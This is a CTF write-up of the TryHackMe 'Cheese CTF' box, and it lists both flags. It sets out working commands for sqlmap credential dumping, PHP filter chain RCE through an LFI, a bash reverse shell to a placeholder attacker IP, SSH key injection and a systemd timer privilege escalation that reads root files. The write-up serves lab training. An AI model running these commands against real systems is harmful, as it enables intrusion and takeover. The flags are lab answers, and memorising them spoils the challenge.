---
tags:
  - CTF
  - TryHackMe
  - writeup
  - sqli
  - sqlmap
  - lfi
  - php-filter-chain
  - rce
  - authorized-keys
  - systemd-timer
  - suid
  - xxd
  - linux-privesc
  - portspoof
difficulty: Easy
platform: TryHackMe
date: 2026-04-07
status: Pwned ✅
flags:
  user: THM{9f2ce3df1beeecaf695b3a8560c682704c31b17a}
  root: THM{dca75486094810807faf4b7b0a929b11e5e0167c}
---

# Cheese CTF — TryHackMe

---

## Summary

Cheese CTF presents an Apache-hosted PHP web application with a login panel vulnerable to SQL injection. SQLMap extracted an MD5 hash for user `comte`, which resisted cracking via standard wordlists and crackstation. A secondary endpoint — `secret-script.php` — exposed an LFI vulnerability via an unsanitized `file` parameter accepting `php://filter` stream wrappers. Using the synacktiv PHP filter chain generator, this was escalated to unauthenticated RCE as `www-data`. A world-writable `authorized_keys` file in comte's home directory allowed SSH key injection, granting shell access as comte. From there, a misconfigured world-writable `exploit.timer` systemd unit was used to trigger a root-owned service that created a SUID `xxd` binary at `/opt/xxd`, which was then used to read the root flag directly.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `THM{9f2ce3df1beeecaf695b3a8560c682704c31b17a}` |
| Root flag | `THM{dca75486094810807faf4b7b0a929b11e5e0167c}` |

---

## Enumeration

### /etc/hosts

```bash
sudo echo "10.145.132.15     cheeseshop.thm" >> /etc/hosts
```

### nmap

```bash
nmap -sV -sC -p- <TARGET_IP>
# Legitimate open ports: 22 (SSH), 80 (HTTP/Apache)
# Note: portspoof redirects all other TCP ports to 4444 with fake banners
```

> [!warning]
> **Portspoof Will Wreck Your Nmap Results**
> This box runs `portspoof` via a root-owned `twist.sh` startup script using iptables NAT rules to redirect all TCP ports except 22 and 80 to port 4444, returning fake service banners. If your scan shows dozens of open ports with strange services, you have hit portspoof. Focus on what responds legitimately and ignore the noise.

### Web Recon — dirsearch

```bash
dirsearch -u http://<TARGET_IP>
```

| Path | Status | Notes |
|------|--------|-------|
| `/login.php` | 200 | Login panel — primary target |
| `/orders.html` | 200 | Static page |
| `/users.html` | 200 | Static page |
| `/images/` | 200 | Directory listing |
| `/server-status` | 403 | Blocked |

### Extended Recon — SecLists

```bash
dirsearch -u http://<TARGET_IP> -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
# Found: /messages.html — hints at secret-script.php endpoint
```

Key discovery from `/messages.html`:

```
http://cheeseshop.thm/secret-script.php?file=php://filter/resource=supersecretmessageforadmin
```

The `file` parameter accepts `php://filter` stream wrappers without sanitization — LFI confirmed.

---

## Step 1 — SQLi via SQLMap: Extracting Credentials

Login panel at `/login.php` appeared injection-resistant via browser testing. Captured the POST request with Burp Suite, saved to `r.txt`, and ran SQLMap at elevated risk/level:

```bash
sqlmap -r r.txt --risk 3 --level 5 --threads 10 --batch --dbs --dump
```

SQLMap identified the database and dumped a users table:

| Hash | Username |
|------|----------|
| `5b0c2e1b4fe1410e47f26feff7f4fc4c` | `comte` |

---

## Step 2 — Hash Cracking Attempt (Dead End)

Hash is 32-char hex — MD5 format.

```bash
# hashcat MD5 with best64 rules
hashcat -m 0 -a 0 -o cracked.txt hash.txt /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule

# john raw-md5
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Neither worked. Crackstation also returned no result. Pivoted to further web enumeration.

> [!warning]
> **Don't Burn Time on Resistant Hashes**
> If John, hashcat with rules, and crackstation all strike out, move on. Set a time limit and pivot. The credential may not be needed at all — the real entry path is often somewhere else entirely.

---

## Step 3 — PHP Filter Chain RCE (synacktiv)

The `secret-script.php?file=` parameter accepts `php://filter` wrappers. Standard LFI escalated to RCE using the synacktiv PHP filter chain generator, which abuses chained `iconv` encoding conversions to synthesize arbitrary PHP code in memory at read time — no file write required.

```bash
git clone https://github.com/synacktiv/php_filter_chain_generator.git
cd php_filter_chain_generator

# Step 1: Verify RCE with phpinfo()
python3 php_filter_chain_generator.py --chain '<?php phpinfo(); ?>'
# Append chain to: secret-script.php?file=<CHAIN>
# phpinfo() renders in browser — RCE confirmed

# Step 2: Generate URL-encoded cmd shell chain
ENCODED_CHAIN=$(python3 -c "
import urllib.parse, subprocess
chain = subprocess.check_output(
    ['python3', 'php_filter_chain_generator.py', '--chain', '<?php system(\$_GET[\"cmd\"]); ?>'],
    stderr=subprocess.DEVNULL
).decode().strip().split('\n')[-1]
print(urllib.parse.quote(chain, safe=''))
")

# Step 3: Verify code execution
curl -s "http://cheeseshop.thm/secret-script.php?file=${ENCODED_CHAIN}&cmd=id" \
  | strings | grep "uid="
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

> [!important]
> **URL-Encode the Filter Chain**
> The chain contains `|` pipe characters that shells and curl will misinterpret if passed raw. Use Python's `urllib.parse.quote()` to encode the chain before embedding it in the query string. Passing it as a bare shell variable will silently break the exploit.

> [!tip]
> **Verify RCE Before Escalating**
> Always confirm execution with `id` before launching a reverse shell. If the chain breaks silently, you won't know whether the problem is the chain or the shell command. Keep proof-of-concept and payload as separate steps.

```bash
# Step 4: Start listener
nc -lvnp 4444

# Step 5: Trigger reverse shell — --data-urlencode handles encoding cleanly
curl -s "http://cheeseshop.thm/secret-script.php?file=${ENCODED_CHAIN}" \
  --get \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'"

# Step 6: Stabilize shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z
stty raw -echo; fg
```

---

## Step 4 — SSH Key Injection via World-Writable authorized_keys

Running as `www-data`, enumeration of `/home/comte/.ssh/` revealed:

```bash
ls -la /home/comte/.ssh/
# -rw-rw-rw- 1 comte comte 0 Mar 25 2024 authorized_keys
```

World-writable and empty. The `.sudo_as_admin_successful` file in comte's home directory confirms he has used sudo previously.

```bash
# On Kali — generate keypair if needed
ssh-keygen -t rsa -b 2048 -f ~/.ssh/id_rsa -N ""
cat ~/.ssh/id_rsa.pub

# On target as www-data — inject public key
echo "ssh-rsa AAAA...your_public_key... kali@kali" >> /home/comte/.ssh/authorized_keys

# On Kali — SSH in as comte
ssh -i ~/.ssh/id_rsa comte@cheeseshop.thm

# Grab user flag
cat /home/comte/user.txt
# THM{9f2ce3df1beeecaf695b3a8560c682704c31b17a}
```

> [!note]
> **World-Writable authorized_keys Is an Instant Lateral Move**
> SSH `authorized_keys` should be chmod 600 and owned by the target user. When world-writable, any user on the system can inject a public key and authenticate as that account — no password, no hash cracking, no noise beyond the SSH login itself.

---

## Step 5 — Systemd Timer Privesc to Root

```bash
sudo -l
# (ALL) NOPASSWD: /bin/systemctl daemon-reload
# (ALL) NOPASSWD: /bin/systemctl restart exploit.timer
# (ALL) NOPASSWD: /bin/systemctl start exploit.timer
# (ALL) NOPASSWD: /bin/systemctl enable exploit.timer

cat /etc/systemd/system/exploit.service
# ExecStart=/bin/bash -c "/bin/cp /usr/bin/xxd /opt/xxd && /bin/chmod +sx /opt/xxd"
# Runs as root — creates SUID xxd at /opt/xxd

cat /etc/systemd/system/exploit.timer
# OnBootSec= (blank — timer never fires)

ls -la /etc/systemd/system/exploit.*
# exploit.service: -rw-r--r-- root root (not writable)
# exploit.timer:   -rwxrwxrwx root root (world-writable)
```

The timer is world-writable. The service already does the work. Fix the blank `OnBootSec` so the timer fires, then start it:

```bash
# Step 1: Write a valid timer
cat > /etc/systemd/system/exploit.timer << 'EOF'
[Unit]
Description=Exploit Timer
[Timer]
OnBootSec=1
OnActiveSec=1
[Install]
WantedBy=timers.target
EOF

# Step 2: Reload and start
sudo /bin/systemctl daemon-reload
sudo /bin/systemctl start exploit.timer

# Step 3: Confirm SUID binary was created
ls -la /opt/xxd
# -rwsr-sr-x 1 root root 18712 ...

# Step 4: Read root flag using SUID xxd
/opt/xxd /root/root.txt | xxd -r
# THM{dca75486094810807faf4b7b0a929b11e5e0167c}
```

> [!tip]
> **xxd as a SUID File Read Primitive**
> `xxd` with SUID set runs as root and can read any file on the system. It outputs a hex dump — pipe it through `xxd -r` to reverse back to readable text. This is a GTFOBins classic. Any SUID binary that reads file content is a potential flag-reader even without spawning a full shell.

> [!note]
> **Systemd Timer and Service Are Separate Attack Surfaces**
> If you can write the timer but not the service, you still control when the service fires. If the service runs as root and does something useful, a writable timer is all you need. Always check both unit files independently — permissions are often set inconsistently.

---

## Attack Chain Summary

```
Port 80 HTTP → dirsearch → /login.php discovered
→ SQLMap (risk 3 / level 5) → users table → comte MD5 hash
→ Hash cracking failed (rockyou + rules + crackstation) → pivot
→ SecLists dirsearch → /messages.html → secret-script.php discovered
→ secret-script.php?file=php://filter/... → LFI confirmed
→ synacktiv php_filter_chain_generator → phpinfo() RCE confirmed
→ URL-encoded chain + --data-urlencode reverse shell → www-data shell
→ /home/comte/.ssh/authorized_keys world-writable (rw-rw-rw-)
→ SSH key injection → ssh as comte
→ cat user.txt → User flag
→ sudo -l → systemctl on exploit.timer only
→ exploit.timer world-writable, OnBootSec blank → timer never fired
→ Rewrote timer with OnBootSec=1 / OnActiveSec=1
→ sudo daemon-reload + start exploit.timer
→ exploit.service runs as root → SUID xxd at /opt/xxd
→ /opt/xxd /root/root.txt | xxd -r → Root flag
```

---

## Key Concepts

**PHP Filter Chain RCE**
PHP's `php://filter` stream wrapper was designed for transforming data during file reads. Researchers discovered that chaining multiple `iconv` encoding conversions can manipulate bytes in a controlled way that synthesizes arbitrary PHP code in memory — no file write needed. Any LFI that accepts `php://filter` without sanitizing the wrapper scheme is potentially exploitable for unauthenticated RCE. The synacktiv `php_filter_chain_generator` automates building these chains from a target PHP payload.

**Portspoof as a Recon Countermeasure**
Portspoof uses iptables NAT PREROUTING rules to redirect entire port ranges to a single listener that returns fake service banners. The result is a target that appears to have hundreds of open services that don't actually exist. Recognizing portspoof behavior early saves significant time — if your scan returns dozens of exotic open ports, check for iptables NAT rules and focus on what's actually serving real content.

**World-Writable authorized_keys**
SSH `authorized_keys` files should be owned by the target user and chmod 600. When world-writable, any user on the system can inject a public key and authenticate as that account with no password. In both CTFs and real engagements, always check `.ssh/` directory and file permissions whenever you gain access to a home directory.

**Systemd Timer Privilege Escalation**
Systemd timers are two-part: a `.timer` unit defines when to fire, and a `.service` unit defines what to run. If you can write the timer but not the service, you still control execution timing. If the service runs as root and performs a useful action, a writable timer is all you need. The key detail here was `OnBootSec` being blank — the timer was deployed but never configured to fire.

**SUID xxd as a File Read Primitive**
`xxd` converts binary data to hex and back. With the SUID bit set and owned by root, it reads any file on the system regardless of permissions. Piping output through `xxd -r` reverses the hex dump to plaintext. This is a GTFOBins technique applicable whenever you control a SUID binary that reads file content — no shell escalation needed to retrieve a flag.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Manual login form injection via browser | Form appeared resistant without automated tooling |
| MD5 hash cracking with rockyou + best64 | Hash not in common wordlists |
| Crackstation lookup | Hash not in database |
| `sudo -l` as www-data | Prompted for password — no sudo access |
| Writing to `exploit.service` | Root-owned, not writable |

---

## Lessons Learned

1. **Set a time limit on hash cracking.** If rockyou with rules and an online lookup both fail, the hash is probably not crackable with standard tooling. Pivot to other attack surfaces rather than running increasingly exotic wordlists.

2. **URL-encode filter chains explicitly.** Pipe characters in PHP filter chains will be misinterpreted by shells and HTTP clients if passed raw. Always encode the chain before embedding it in a query string — silent failures are common when skipping this step.

3. **Check SSH directory permissions early.** `ls -la ~/.ssh/` on any account you can reach is a fast lateral movement check. World-writable `authorized_keys` is an instant account takeover with zero noise.

4. **Systemd unit files have separate writable surfaces.** Timer and service files are independent. A writable timer combined with a useful service is still a privesc path even when the service itself is locked down. Always check both files independently.

5. **SUID binaries don't need to give you a shell to be useful.** GTFOBins covers file read, file write, and shell escape for dozens of binaries. `xxd` with SUID is a clean root file-read primitive that retrieves flags without modifying anything else on the system.

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `dirsearch` | Web directory and file brute-force |
| `sqlmap` | Automated SQL injection and data extraction |
| `hashcat` | GPU-accelerated password hash cracking |
| `john` | CPU-based hash cracking |
| `php_filter_chain_generator` | PHP filter chain RCE payload generator |
| `curl` | HTTP request execution with URL encoding |
| `nc` | Reverse shell listener |
| `ssh-keygen` | SSH keypair generation |
| `xxd` | Hex dump utility / SUID file read primitive |

---

*TryHackMe — Cheese CTF | Pwned*
